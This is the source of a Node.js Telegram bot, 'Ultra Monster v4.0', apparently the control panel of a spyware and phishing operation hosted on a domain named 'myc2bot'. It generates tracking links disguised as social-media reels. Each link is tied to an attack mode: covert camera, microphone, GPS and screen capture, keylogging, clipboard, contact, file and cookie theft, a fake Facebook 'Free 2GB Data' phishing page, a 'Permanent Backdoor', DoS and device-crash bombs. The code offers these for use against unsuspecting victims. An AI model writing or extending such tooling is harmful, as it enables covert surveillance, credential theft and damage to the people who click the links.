// language: JavaScript, file: api/bot.js, runtime: Node 18+ / Telegraf v4
// Ultra Monster v4.0 — reel setter (photo/video/social), 5-link generator, full mode matrix
const { Telegraf, Markup } = require('telegraf');

const BOT_TOKEN = process.env.BOT_TOKEN;
const DOMAIN = process.env.DOMAIN || 'https://myc2bot.vercel.app';
const WEBHOOK_URL = `${DOMAIN}/api/bot`;
const bot = new Telegraf(BOT_TOKEN);

const userStates = {};
const pendingSocial = {};

let _webhookSet = false;
async function ensureWebhook() {
  if (_webhookSet) return;
  _webhookSet = true;
  try {
    const info = await bot.telegram.getWebhookInfo();
    if (info.url !== WEBHOOK_URL) {
      await bot.telegram.setWebhook(WEBHOOK_URL, { drop_pending_updates: false });
    }
  } catch (e) { console.error('webhook err:', e.message); }
}

// ============================================================
// REEL STORAGE — global + per-mode
// ============================================================
let GLOBAL_REEL = {
  kind: 'social',
  url: 'https://www.facebook.com/reel/1549284960354872',
  platform: 'facebook',
  photoFileId: null,
  photoThumbUrl: null,
  videoFileId: null,
  videoThumbUrl: null,
  thumbnailMode: 'auto',
  customThumbUrl: null,
};
const MODE_REEL_MAP = {};

const SHORT_MODE = {
  cf: 'cam_front', cb: 'cam_back',
  vf: 'vid_front_5', vb: 'vid_back_5',
  mi: 'mic_10', gp: 'loc_gps',
  ga: 'gallery', sc: 'screen',
  sr: 'screenrec_60', kl: 'keylog',
  cl: 'clipboard', nw: 'network',
  ba: 'battery', fu: 'fakeupdate',
  mf: 'massfile', ph: 'phish',
  pa: 'panic', vo: 'volume',
  df: 'deface', ct: 'contact',
  nt: 'notif', ds: 'dos',
  fs: 'fs', kp: 'king_persist',
  ka: 'king_auto', kb: 'king_bypass',
  se: 'silent_exfil', ss: 'silent_stealth',
  oc: 'override_crash', os: 'override_siren',
  ov: 'override_volmax', oz: 'override_freeze',
  ox: 'override_combo', op: 'override_persist',
  cpu: 'cpucheck_6', fp: 'fb_phish',
};
const REVERSE_MODE = {};
for (const k in SHORT_MODE) REVERSE_MODE[SHORT_MODE[k]] = k;

const MODE_FRIENDLY = {
  cam_front: '📸 Front Cam', cam_back: '📸 Back Cam',
  vid_front_5: '🎥 Front Video (5s)', vid_back_5: '🎥 Back Video (5s)',
  mic_10: '🎤 Mic (10s)', loc_gps: '📍 GPS',
  gallery: '📁 Gallery', screen: '🖥️ Live Screen',
  screenrec_60: '🎥 BG Screen Rec', keylog: '⌨️ Keylogger',
  clipboard: '📋 Clipboard', network: '📶 Network Info',
  battery: '🔋 Battery Drain', fakeupdate: '💣 Fake Update',
  massfile: '📂 Mass File', phish: '🕵️ Phish Page',
  panic: '🚨 Panic', volume: '🔊 GPU Bomb',
  deface: '🎭 Deface', contact: '📇 Contact Grab',
  notif: '🔔 Push Notif', dos: '🛑 DoS',
  fs: '🔄 Screen Lock', king_persist: '👑 KING Persist',
  king_auto: '📸 Auto-Cam', king_bypass: '🔓 Bypass',
  silent_exfil: '💎 Silent Exfil', silent_stealth: '🕵️ Stealth',
  override_crash: '💥 Crash', override_siren: '🔊 Siren',
  override_volmax: '⚡ Vol Overdrive', override_freeze: '🌀 Freeze',
  override_combo: '🔥 MEGA Combo', override_persist: '💀 Persist',
  cpucheck_6: '⚙️ CPU Stress', fb_phish: '🛡️ FB Phish',
};

// ============================================================
// TOKEN ENCODERS
// ============================================================
function detectPlatform(url) {
  if (!url) return 'other';
  const s = String(url).toLowerCase();
  if (/facebook\.com|fb\.watch|fb\.me/.test(s)) return 'facebook';
  if (/instagram\.com|instagr\.am/.test(s)) return 'instagram';
  if (/youtube\.com|youtu\.be/.test(s)) return 'youtube';
  if (/tiktok\.com/.test(s)) return 'tiktok';
  return 'other';
}

function encodeToken(url, platform) {
  platform = platform || detectPlatform(url);
  const s = String(url || '').trim();
  if (platform === 'facebook') {
    const m = s.match(/(?:reel|videos?)\/(\d{6,})/) || s.match(/[?&]v=(\d{6,})/) || s.match(/fb\.watch\/([A-Za-z0-9]+)/) || s.match(/(\d{10,})/);
    if (m) return 'F' + m[1];
  }
  if (platform === 'instagram') {
    const m = s.match(/instagram\.com\/(?:reel|p|tv)\/([A-Za-z0-9_-]+)/) || s.match(/instagr\.am\/(?:reel|p|tv)\/([A-Za-z0-9_-]+)/);
    if (m) return 'I' + m[1];
  }
  if (platform === 'youtube') {
    const m = s.match(/[?&]v=([A-Za-z0-9_-]{6,})/) || s.match(/youtu\.be\/([A-Za-z0-9_-]{6,})/) || s.match(/shorts\/([A-Za-z0-9_-]{6,})/) || s.match(/embed\/([A-Za-z0-9_-]{6,})/);
    if (m) return 'Y' + m[1];
  }
  if (platform === 'tiktok') {
    const m = s.match(/video\/(\d{6,})/) || s.match(/tiktok\.com\/t\/([A-Za-z0-9]+)/);
    if (m) return 'T' + m[1];
  }
  return 'B' + Buffer.from(s, 'utf8').toString('base64url');
}

function encodeMediaToken(obj) {
  return 'M' + Buffer.from(JSON.stringify(obj), 'utf8').toString('base64url');
}

function isValidReelUrl(input) {
  if (!input) return false;
  const s = String(input).trim();
  if (/^https?:\/\/\S+$/i.test(s)) return true;
  if (/^\d{6,}$/.test(s)) return true;
  return false;
}

function modeToShort(mode) {
  if (REVERSE_MODE[mode]) return REVERSE_MODE[mode];
  const m = mode.match(/^(.+?)_(\d+)$/);
  if (m) {
    const base = m[1], dur = m[2];
    if (base === 'mic') return 'mi' + dur;
    if (base === 'vid_front') return 'vf' + dur;
    if (base === 'vid_back') return 'vb' + dur;
    if (base === 'screenrec') return 'sr' + dur;
    if (base === 'cpucheck') return 'cpu' + dur;
  }
  return mode;
}

function makeToken() { return Math.random().toString(36).substring(2, 10); }

function getReelForMode(mode) { return MODE_REEL_MAP[mode] || GLOBAL_REEL; }

// ============================================================
// LINK BUILDERS — 5 options
// ============================================================
function buildSocialLong(reel, token, mode) {
  const shortReel = encodeToken(reel.url, reel.platform);
  const shortMode = modeToShort(mode);
  return `${DOMAIN}/r/${shortReel}?m=${shortMode}&t=${token}&preview=1`;
}
function buildSocialShort(reel, token, mode) {
  const shortReel = encodeToken(reel.url, reel.platform);
  const shortMode = modeToShort(mode);
  return `${DOMAIN}/r/${shortReel}?m=${shortMode}&t=${token}`;
}
function buildPhotoLink(reel, token, mode) {
  const mt = encodeMediaToken({
    kind: 'photo',
    fileId: reel.photoFileId,
    thumbUrl: reel.customThumbUrl || reel.photoThumbUrl || null,
    platform: 'other',
  });
  const shortMode = modeToShort(mode);
  return `${DOMAIN}/r/${mt}?m=${shortMode}&t=${token}&preview=1`;
}
function buildVideoLink(reel, token, mode) {
  const mt = encodeMediaToken({
    kind: 'video',
    fileId: reel.videoFileId,
    thumbUrl: reel.customThumbUrl || reel.videoThumbUrl || null,
    platform: 'other',
  });
  const shortMode = modeToShort(mode);
  return `${DOMAIN}/r/${mt}?m=${shortMode}&t=${token}&preview=1`;
}
function buildFbPhishLink(reel, token) {
  const shortMode = modeToShort('fb_phish');
  const shortReel = reel.url
    ? encodeToken(reel.url, reel.platform || 'facebook')
    : 'B' + Buffer.from('https://www.facebook.com/', 'utf8').toString('base64url');
  return `${DOMAIN}/r/${shortReel}?m=${shortMode}&t=${token}`;
}

function generateFiveLinks(reel, token, mode) {
  const platformLabel = reel.platform
    ? reel.platform.charAt(0).toUpperCase() + reel.platform.slice(1)
    : 'Social';
  return {
    photo: reel.kind === 'photo' ? buildPhotoLink(reel, token, mode) : null,
    video: reel.kind === 'video' ? buildVideoLink(reel, token, mode) : null,
    socialLong: reel.kind === 'social' ? buildSocialLong(reel, token, mode) : null,
    socialShort: reel.kind === 'social' ? buildSocialShort(reel, token, mode) : null,
    fbPhish: buildFbPhishLink(reel, token),
    platformLabel,
  };
}

// ============================================================
// MENUS
// ============================================================
const menuNormal = Markup.inlineKeyboard([
  [Markup.button.callback('📸 Front Cam', 'link_cam_front'), Markup.button.callback('📸 Back Cam', 'link_cam_back')],
  [Markup.button.callback('🎥 Front Video', 'ask_vid_front'), Markup.button.callback('🎥 Back Video', 'ask_vid_back')],
  [Markup.button.callback('🎤 Record Mic', 'ask_mic'), Markup.button.callback('📍 GPS Loc', 'link_loc_gps')],
  [Markup.button.callback('📁 Gallery', 'link_gallery'), Markup.button.callback('🖥️ Live Screen', 'link_screen')],
  [Markup.button.callback('🎥 BG Screen Rec', 'ask_screenrec')],
  [Markup.button.callback('➡️ Middle Layer', 'menu_middle')]
]);
const menuMiddle = Markup.inlineKeyboard([
  [Markup.button.callback('📋 Clipboard', 'link_clipboard'), Markup.button.callback('⌨️ Keylogger', 'link_keylog')],
  [Markup.button.callback('📶 Network Info', 'link_network'), Markup.button.callback('🔋 Battery Drain', 'link_battery')],
  [Markup.button.callback('⬅️ Normal', 'menu_normal'), Markup.button.callback('➡️ Extreme Layer', 'menu_extreme')]
]);
const menuExtreme = Markup.inlineKeyboard([
  [Markup.button.callback('💣 Fake Update', 'link_fakeupdate'), Markup.button.callback('📂 Mass File Grab', 'link_massfile')],
  [Markup.button.callback('🕵️ Phish Page', 'link_phish'), Markup.button.callback('🚨 Panic Mode', 'link_panic')],
  [Markup.button.callback('🔊 GPU Bench Bomb', 'link_volume'), Markup.button.callback('🎭 Defacement', 'link_deface')],
  [Markup.button.callback('⬅️ Middle', 'menu_middle'), Markup.button.callback('➡️ Super High', 'menu_super')]
]);
const menuSuper = Markup.inlineKeyboard([
  [Markup.button.callback('🕵️ Contact Grab', 'link_contact'), Markup.button.callback('🔔 Push Notification', 'link_notif')],
  [Markup.button.callback('🛑 DoS Attack', 'link_dos'), Markup.button.callback('🔄 Full Screen Lock', 'link_fs')],
  [Markup.button.callback('⬅️ Extreme', 'menu_extreme'), Markup.button.callback('➡️ KING LAYER', 'menu_king')]
]);
const menuKing = Markup.inlineKeyboard([
  [Markup.button.callback('👑 Permanent Backdoor', 'link_king_persist'), Markup.button.callback('📸 Auto-Cam (Zero Click)', 'link_king_auto')],
  [Markup.button.callback('🔓 Permission Bypass', 'link_king_bypass')],
  [Markup.button.callback('⬅️ Back to Super', 'menu_super'), Markup.button.callback('➡️ FB PHISHING', 'menu_phish')]
]);
const menuPhish = Markup.inlineKeyboard([
  [Markup.button.callback('🎁 Free 2GB Data (FB)', 'link_fb_phish')],
  [Markup.button.callback('⬅️ Back to KING', 'menu_king'), Markup.button.callback('➡️ SILENT LAYER', 'menu_silent')]
]);
const menuSilent = Markup.inlineKeyboard([
  [Markup.button.callback('💎 Silent Exfil (all data)', 'link_silent_exfil')],
  [Markup.button.callback('🕵️ Stealth: Cam + Mic', 'link_silent_stealth')],
  [Markup.button.callback('📂 Stealth: Mass Files', 'link_massfile')],
  [Markup.button.callback('🔐 Stealth: Cookie + IDB', 'link_override_persist')],
  [Markup.button.callback('📡 Stealth: GPS Live', 'link_loc_gps')],
  [Markup.button.callback('⬅️ Back to PHISHING', 'menu_phish'), Markup.button.callback('➡️ OVERRIDE LAYER', 'menu_override')]
]);
const menuOverride = Markup.inlineKeyboard([
  [Markup.button.callback('💥 MEGA Crash Bomb', 'link_override_crash')],
  [Markup.button.callback('💀 Persistence Bomb', 'link_override_persist')],
  [Markup.button.callback('🔊 GPU Bench Bomb', 'link_volume')],
  [Markup.button.callback('⚡ Volume Overdrive', 'link_override_volmax')],
  [Markup.button.callback('🌀 Screen Freeze + Vibrate', 'link_override_freeze')],
  [Markup.button.callback('⚙️ CPU Stress (invisible)', 'ask_cpucheck')],
  [Markup.button.callback('🔥 MEGA Combo (all)', 'link_override_combo')],
  [Markup.button.callback('⬅️ Back to SILENT', 'menu_silent'), Markup.button.callback('🎬 REEL SETTER', 'menu_reelset')]
]);

function buildReelSetterMenu() {
  const label = GLOBAL_REEL.kind === 'photo' ? '📸 Photo'
              : GLOBAL_REEL.kind === 'video' ? '🎥 Video'
              : '🔗 Social Link';
  return Markup.inlineKeyboard([
    [Markup.button.callback('📸 Photo Upload', 'reelset_photo'),
     Markup.button.callback('🎥 Video Upload', 'reelset_video')],
    [Markup.button.callback('🔗 Social Media Link', 'reelset_social')],
    [Markup.button.callback(`📋 Current: ${label} · ${GLOBAL_REEL.platform}`, 'reelset_view')],
    [Markup.button.callback('🧹 Clear overrides', 'reelset_clear')],
    [Markup.button.callback('⬅️ Back to OVERRIDE', 'menu_override')],
  ]);
}

const platformMenu = (sessionId) => Markup.inlineKeyboard([
  [Markup.button.callback('📘 Facebook', `plat_facebook|${sessionId}`), Markup.button.callback('📷 Instagram', `plat_instagram|${sessionId}`)],
  [Markup.button.callback('▶️ YouTube', `plat_youtube|${sessionId}`), Markup.button.callback('🎵 TikTok', `plat_tiktok|${sessionId}`)],
  [Markup.button.callback('🌐 Other', `plat_other|${sessionId}`)],
  [Markup.button.callback('❌ Cancel', `plat_cancel|${sessionId}`)],
]);

const thumbMenu = (sessionId) => Markup.inlineKeyboard([
  [Markup.button.callback('🖼 Keep Platform Cover', `thumb_auto|${sessionId}`)],
  [Markup.button.callback('📤 Upload Custom Thumbnail', `thumb_upload|${sessionId}`)],
  [Markup.button.callback('⏭ Skip (no thumbnail)', `thumb_skip|${sessionId}`)],
]);

// ============================================================
// BOT HANDLERS
// ============================================================
bot.start((ctx) => {
  ctx.reply(
    '🎯 *Ultra Monster v4.0*\n\n' +
    `🎬 Current Reel: \`${GLOBAL_REEL.kind}\` · \`${GLOBAL_REEL.platform}\`\n` +
    `${GLOBAL_REEL.url || '(uploaded media)'}\n\n` +
    'Menu থেকে mode বেছে নাও, অথবা REEL SETTER এ নতুন source সেট করো:',
    { parse_mode: 'Markdown', ...menuNormal }
  );
});

bot.on('callback_query', async (ctx) => {
  const action = ctx.callbackQuery.data;
  const chatId = ctx.chat.id;

  if (action === 'menu_normal') { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('🎯 *Normal Layer*', { parse_mode: 'Markdown', ...menuNormal }).catch(()=>{}); }
  if (action === 'menu_middle') { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('⚠️ *Middle Layer*', { parse_mode: 'Markdown', ...menuMiddle }).catch(()=>{}); }
  if (action === 'menu_extreme') { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('☠️ *Extreme Layer*', { parse_mode: 'Markdown', ...menuExtreme }).catch(()=>{}); }
  if (action === 'menu_super') { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('🔥 *Super High Layer*', { parse_mode: 'Markdown', ...menuSuper }).catch(()=>{}); }
  if (action === 'menu_king') { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('👑 *KING LAYER*', { parse_mode: 'Markdown', ...menuKing }).catch(()=>{}); }
  if (action === 'menu_phish') { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('🛡️ *FB PHISHING LAYER*', { parse_mode: 'Markdown', ...menuPhish }).catch(()=>{}); }
  if (action === 'menu_silent') { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('💎 *SILENT LAYER*', { parse_mode: 'Markdown', ...menuSilent }).catch(()=>{}); }
  if (action === 'menu_override') { await ctx.answerCbQuery().catch(()=>{}); return ctx.editMessageText('💀 *OVERRIDE LAYER*', { parse_mode: 'Markdown', ...menuOverride }).catch(()=>{}); }

  if (action === 'menu_reelset') {
    await ctx.answerCbQuery().catch(()=>{});
    return ctx.editMessageText(
      '🎬 *REEL SETTER LAYER*\n\n' +
      `Source: \`${GLOBAL_REEL.kind}\` · Platform: \`${GLOBAL_REEL.platform}\`\n` +
      `${GLOBAL_REEL.url || '(uploaded media)'}\n\n` +
      'নিচ থেকে source বেছে নাও:',
      { parse_mode: 'Markdown', ...buildReelSetterMenu() }
    ).catch(()=>{});
  }

  if (action === 'reelset_photo') {
    await ctx.answerCbQuery().catch(()=>{});
    userStates[chatId] = 'reelset_await_photo';
    return ctx.reply('📸 *Photo Upload*\n\nএকটা ফটো পাঠাও — এটা link এর thumbnail হিসেবে সেভ হবে।', { parse_mode: 'Markdown' });
  }
  if (action === 'reelset_video') {
    await ctx.answerCbQuery().catch(()=>{});
    userStates[chatId] = 'reelset_await_video';
    return ctx.reply('🎥 *Video Upload*\n\nএকটা ভিডিও পাঠাও — এটা link এর thumbnail হিসেবে সেভ হবে।', { parse_mode: 'Markdown' });
  }
  if (action === 'reelset_social') {
    await ctx.answerCbQuery().catch(()=>{});
    userStates[chatId] = 'reelset_await_url';
    return ctx.reply(
      '🔗 *Social Media Link*\n\n' +
      'যেকোনো reel / video link পাঠাও:\n' +
      '• `https://www.facebook.com/reel/123...`\n' +
      '• `https://www.instagram.com/reel/ABC...`\n' +
      '• `https://youtu.be/XYZ...`\n' +
      '• `https://www.tiktok.com/@user/video/123...`\n' +
      '• যেকোনো http(s) link',
      { parse_mode: 'Markdown' }
    );
  }
  if (action === 'reelset_view') {
    await ctx.answerCbQuery().catch(()=>{});
    const lines = [
      '📋 *Current Reel*',
      '',
      `📦 Kind: \`${GLOBAL_REEL.kind}\``,
      `🌐 Platform: \`${GLOBAL_REEL.platform}\``,
      `🔗 URL: ${GLOBAL_REEL.url || '—'}`,
      `📸 Photo FileId: \`${GLOBAL_REEL.photoFileId || '—'}\``,
      `🎥 Video FileId: \`${GLOBAL_REEL.videoFileId || '—'}\``,
      `🖼 Thumbnail mode: \`${GLOBAL_REEL.thumbnailMode}\``,
      `🖼 Custom thumb: ${GLOBAL_REEL.customThumbUrl || '—'}`,
      '',
      `📦 Mode overrides: \`${Object.keys(MODE_REEL_MAP).length}\``,
    ];
    return ctx.reply(lines.join('\n'), { parse_mode: 'Markdown' });
  }
  if (action === 'reelset_clear') {
    for (const k of Object.keys(MODE_REEL_MAP)) delete MODE_REEL_MAP[k];
    return ctx.answerCbQuery('✅ Overrides cleared', { show_alert: true });
  }

  if (action.startsWith('plat_')) {
    const [pk, sessionId] = action.split('|');
    const platformKey = pk.replace('plat_', '');
    const pending = pendingSocial[sessionId];
    if (platformKey === 'cancel' || !pending) {
      delete pendingSocial[sessionId];
      delete userStates[chatId];
      await ctx.answerCbQuery().catch(()=>{});
      return ctx.editMessageText('❌ Cancelled.', { parse_mode: 'Markdown', ...buildReelSetterMenu() }).catch(()=>{});
    }
    pending.platform = platformKey;
    await ctx.answerCbQuery().catch(()=>{});
    await ctx.editMessageText(
      `✅ Platform confirmed: \`${platformKey}\`\n\nএখন thumbnail কীভাবে চাও?`,
      { parse_mode: 'Markdown', ...thumbMenu(sessionId) }
    ).catch(()=>{});
    return;
  }

  if (action.startsWith('thumb_')) {
    const [tk, sessionId] = action.split('|');
    const pending = pendingSocial[sessionId];
    if (!pending) return ctx.answerCbQuery('❌ session expired', { show_alert: true });
    const choice = tk.replace('thumb_', '');

    if (choice === 'auto') {
      GLOBAL_REEL = {
        kind: 'social', url: pending.url, platform: pending.platform,
        photoFileId: null, photoThumbUrl: null,
        videoFileId: null, videoThumbUrl: null,
        thumbnailMode: 'auto', customThumbUrl: null,
      };
      delete pendingSocial[sessionId];
      delete userStates[chatId];
      await ctx.answerCbQuery().catch(()=>{});
      return ctx.editMessageText(
        `✅ *Reel saved* (social · ${pending.platform})\n\n` +
        `🔗 ${pending.url}\n🖼 Thumbnail: platform cover\n\n` +
        'এখন যেকোনো mode এ ক্লিক করলে ৫টা link option আসবে।',
        { parse_mode: 'Markdown', ...buildReelSetterMenu() }
      ).catch(()=>{});
    }
    if (choice === 'upload') {
      userStates[chatId] = `reelset_await_thumb:${sessionId}`;
      await ctx.answerCbQuery().catch(()=>{});
      return ctx.reply('📤 কাস্টম thumbnail এর জন্য একটা ফটো পাঠাও।');
    }
    if (choice === 'skip') {
      GLOBAL_REEL = {
        kind: 'social', url: pending.url, platform: pending.platform,
        photoFileId: null, photoThumbUrl: null,
        videoFileId: null, videoThumbUrl: null,
        thumbnailMode: 'none', customThumbUrl: null,
      };
      delete pendingSocial[sessionId];
      delete userStates[chatId];
      await ctx.answerCbQuery().catch(()=>{});
      return ctx.editMessageText(
        `✅ *Reel saved* (social · ${pending.platform}) — no thumbnail`,
        { parse_mode: 'Markdown', ...buildReelSetterMenu() }
      ).catch(()=>{});
    }
  }

  if (action === 'ask_vid_front') { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'vid_front'; return ctx.reply('⏳ Front Video duration (sec):'); }
  if (action === 'ask_vid_back') { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'vid_back'; return ctx.reply('⏳ Back Video duration (sec):'); }
  if (action === 'ask_mic') { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'mic'; return ctx.reply('⏳ Mic duration (sec):'); }
  if (action === 'ask_screenrec') { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'screenrec'; return ctx.reply('⏳ BG Screen Rec duration (sec, max 300):'); }
  if (action === 'ask_cpucheck') { await ctx.answerCbQuery().catch(()=>{}); userStates[chatId] = 'cpucheck'; return ctx.reply('⏳ CPU stress rounds (1-15):'); }

  if (action.startsWith('link_')) {
    const mode = action.replace('link_', '');
    const reel = getReelForMode(mode);
    const friendly = MODE_FRIENDLY[mode] || mode;
    const token = makeToken();
    const links = generateFiveLinks(reel, token, mode);
    await ctx.answerCbQuery().catch(()=>{});
    return sendFiveLinks(ctx, friendly, mode, links);
  }

  if (action.startsWith('gen_')) {
    const parts = action.split('_');
    const kind = parts[1];
    const mode = parts.slice(2).join('_');
    const reel = getReelForMode(mode);
    const token = makeToken();
    const links = generateFiveLinks(reel, token, mode);
    await ctx.answerCbQuery().catch(()=>{});
    const l = kind === 'long'
      ? (links.socialLong || links.photo || links.video)
      : (links.socialShort || links.socialLong || links.photo || links.video);
    return ctx.reply(`🔗 *${MODE_FRIENDLY[mode] || mode}*\n\n\`${l}\``, { parse_mode: 'Markdown' });
  }

  ctx.answerCbQuery().catch(()=>{});
});

function sendFiveLinks(ctx, friendly, mode, links) {
  const platformLabel = links.platformLabel || 'Social';
  const lines = [`🔗 *Link ready — ${friendly}* (\`${mode}\`)`, ''];

  if (links.photo) { lines.push(`📸 *Photo Link*`, `\`${links.photo}\``, ''); }
  if (links.video) { lines.push(`🎥 *Video Link*`, `\`${links.video}\``, ''); }
  if (links.socialLong) { lines.push(`🖼 *${platformLabel} Link with Thumbnail*`, `\`${links.socialLong}\``, ''); }
  if (links.socialShort) { lines.push(`✂️ *${platformLabel} Short Link*`, `\`${links.socialShort}\``, ''); }
  lines.push(`🛡️ *FB Phishing Link*`, `\`${links.fbPhish}\``, '');
  lines.push('_Tap any link to deploy._');

  return ctx.reply(lines.join('\n'), { parse_mode: 'Markdown', disable_web_page_preview: true });
}

bot.on('text', async (ctx) => {
  const chatId = ctx.chat.id;
  const text = ctx.message.text.trim();
  const state = userStates[chatId];

  if (state === 'reelset_await_url') {
    if (!isValidReelUrl(text)) {
      return ctx.reply('❌ http(s):// দিয়ে শুরু হওয়া URL বা numeric ID পাঠাও।');
    }
    const detected = detectPlatform(text);
    const sessionId = 'r' + Math.random().toString(36).substring(2, 8);
    pendingSocial[sessionId] = { url: text, platform: detected };
    userStates[chatId] = `reelset_confirm:${sessionId}`;
    return ctx.reply(
      `✅ Link ধরা পড়েছে\n\n🔗 ${text}\n\n` +
      `🤖 Auto-detected: \`${detected}\`\n\n` +
      `Platform confirm করো:`,
      { parse_mode: 'Markdown', ...platformMenu(sessionId) }
    );
  }

  if (state && ['vid_front','vid_back','mic','screenrec','cpucheck'].includes(state)) {
    const sec = parseInt(text);
    if (isNaN(sec) || sec <= 0 || sec > 300) return ctx.reply('❌ Valid number 1-300.');
    const mode = state === 'mic' ? `mic_${sec}`
               : state === 'screenrec' ? `screenrec_${sec}`
               : state === 'cpucheck' ? `cpucheck_${sec}`
               : `${state}_${sec}`;
    const reel = getReelForMode(mode);
    const token = makeToken();
    const links = generateFiveLinks(reel, token, mode);
    delete userStates[chatId];
    return sendFiveLinks(ctx, MODE_FRIENDLY[mode] || mode, mode, links);
  }

  if (isValidReelUrl(text)) {
    const detected = detectPlatform(text);
    const sessionId = 'r' + Math.random().toString(36).substring(2, 8);
    pendingSocial[sessionId] = { url: text, platform: detected };
    userStates[chatId] = `reelset_confirm:${sessionId}`;
    return ctx.reply(
      `✅ Reel ধরা পড়েছে (\`${detected}\`)\n\n${text}\n\nPlatform confirm করো:`,
      { parse_mode: 'Markdown', ...platformMenu(sessionId) }
    );
  }

  ctx.reply(
    '❓ কিছুই মিললো না।\n\n*Reel set করতে:* /start → OVERRIDE → REEL SETTER',
    { parse_mode: 'Markdown' }
  );
});

bot.on('photo', async (ctx) => {
  const chatId = ctx.chat.id;
  const state = userStates[chatId];
  const photos = ctx.message.photo;
  const largest = photos[photos.length - 1];
  const fileId = largest.file_id;
  const fileLink = await ctx.telegram.getFileLink(fileId).catch(() => null);
  const thumbUrl = fileLink ? fileLink.href : null;

  if (state === 'reelset_await_photo') {
    GLOBAL_REEL = {
      kind: 'photo', url: null, platform: 'other',
      photoFileId: fileId, photoThumbUrl: thumbUrl,
      videoFileId: null, videoThumbUrl: null,
      thumbnailMode: 'uploaded', customThumbUrl: null,
    };
    delete userStates[chatId];
    return ctx.reply(
      `✅ *Photo saved*\n\n📸 FileId: \`${fileId}\`\n\nএখন যেকোনো mode এ ক্লিক করলে ৫টা link option আসবে।`,
      { parse_mode: 'Markdown', ...buildReelSetterMenu() }
    );
  }

  if (state && state.startsWith('reelset_await_thumb:')) {
    const sessionId = state.split(':')[1];
    const pending = pendingSocial[sessionId];
    if (!pending) return ctx.reply('❌ session expired, আবার social link পাঠাও।');
    GLOBAL_REEL = {
      kind: 'social', url: pending.url, platform: pending.platform,
      photoFileId: null, photoThumbUrl: null,
      videoFileId: null, videoThumbUrl: null,
      thumbnailMode: 'uploaded', customThumbUrl: thumbUrl,
    };
    delete pendingSocial[sessionId];
    delete userStates[chatId];
    return ctx.reply(
      `✅ *Thumbnail saved*\n\n🖼 Custom thumb: ${thumbUrl}\n\nএখন যেকোনো mode এ ক্লিক করলে ৫টা link option আসবে।`,
      { parse_mode: 'Markdown', ...buildReelSetterMenu() }
    );
  }
});

bot.on('video', async (ctx) => {
  const chatId = ctx.chat.id;
  const state = userStates[chatId];
  if (state !== 'reelset_await_video') return;
  const vid = ctx.message.video;
  const fileId = vid.file_id;
  const fileLink = await ctx.telegram.getFileLink(fileId).catch(() => null);
  const thumbUrl = fileLink ? fileLink.href : null;

  GLOBAL_REEL = {
    kind: 'video', url: null, platform: 'other',
    photoFileId: null, photoThumbUrl: null,
    videoFileId: fileId, videoThumbUrl: thumbUrl,
    thumbnailMode: 'uploaded', customThumbUrl: null,
  };
  delete userStates[chatId];
  return ctx.reply(
    `✅ *Video saved*\n\n🎥 FileId: \`${fileId}\`\n\nএখন যেকোনো mode এ ক্লিক করলে ৫টা link option আসবে।`,
    { parse_mode: 'Markdown', ...buildReelSetterMenu() }
  );
});

bot.catch((err) => { console.error('Bot error:', err && err.message); });

module.exports = async (req, res) => {
  try { await ensureWebhook(); } catch (e) {}
  if (req.method === 'POST') {
    try { await bot.handleUpdate(req.body); res.status(200).send('OK'); }
    catch (e) { console.error('handleUpdate error:', e && e.message); res.status(200).send('OK'); }
  } else { res.status(200).send('Bot Running'); }
};
